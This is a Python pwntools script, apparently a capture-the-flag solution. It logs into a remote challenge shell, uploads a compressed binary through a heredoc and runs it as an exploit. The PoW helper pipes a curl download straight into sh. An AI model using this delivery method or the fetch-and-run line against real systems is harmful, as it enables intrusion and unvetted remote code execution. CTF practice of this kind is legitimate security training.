#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'info'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

with open("tiny", "rb") as f:
    data = f.read()

compressed = gzip.compress(data, 9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Size: {len(data)} -> {len(encoded)} b64")

io = remote(HOST, PORT)

io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
io.sendline(solution.encode())

log.info("Waiting for boot...")
io.recvuntil(b"login: ", timeout=180)
log.info("Got login")

io.sendline(b"ctf")
sleep(2)
io.recvuntil(b"$ ", timeout=30)
log.info("Shell ready")

io.sendline(b"cd /tmp")
io.recvuntil(b"$ ", timeout=10)

# Transfer in chunks using heredoc
log.info("Transferring...")
io.sendline(b"cat > /tmp/e.b64 << 'ENDDATA'")
sleep(0.2)

# Send in 60-char lines
for i in range(0, len(encoded), 60):
    line = encoded[i:i+60]
    io.sendline(line.encode())
    sleep(0.01)

io.sendline(b"ENDDATA")
io.recvuntil(b"$ ", timeout=60)
log.info("Transfer done")

# Verify
io.sendline(b"wc -c /tmp/e.b64")
result = io.recvuntil(b"$ ", timeout=10)
log.info(f"Size check: {result.decode(errors='ignore').strip()}")

# Decode
io.sendline(b"base64 -d /tmp/e.b64 > /tmp/e.gz")
io.recvuntil(b"$ ", timeout=10)

io.sendline(b"gunzip /tmp/e.gz")
io.recvuntil(b"$ ", timeout=10)

io.sendline(b"chmod +x /tmp/e")
io.recvuntil(b"$ ", timeout=10)

io.sendline(b"ls -la /tmp/e")
result = io.recvuntil(b"$ ", timeout=10)
log.info(f"File: {result.decode(errors='ignore').strip()}")

io.sendline(b"file /tmp/e")
result = io.recvuntil(b"$ ", timeout=10)
log.info(f"Type: {result.decode(errors='ignore').strip()}")

# Run
log.info("Running exploit...")
io.sendline(b"/tmp/e 2>&1")

# Get output
try:
    while True:
        line = io.recvline(timeout=30)
        print(line.decode(errors='ignore'), end='')
except:
    pass

io.close()
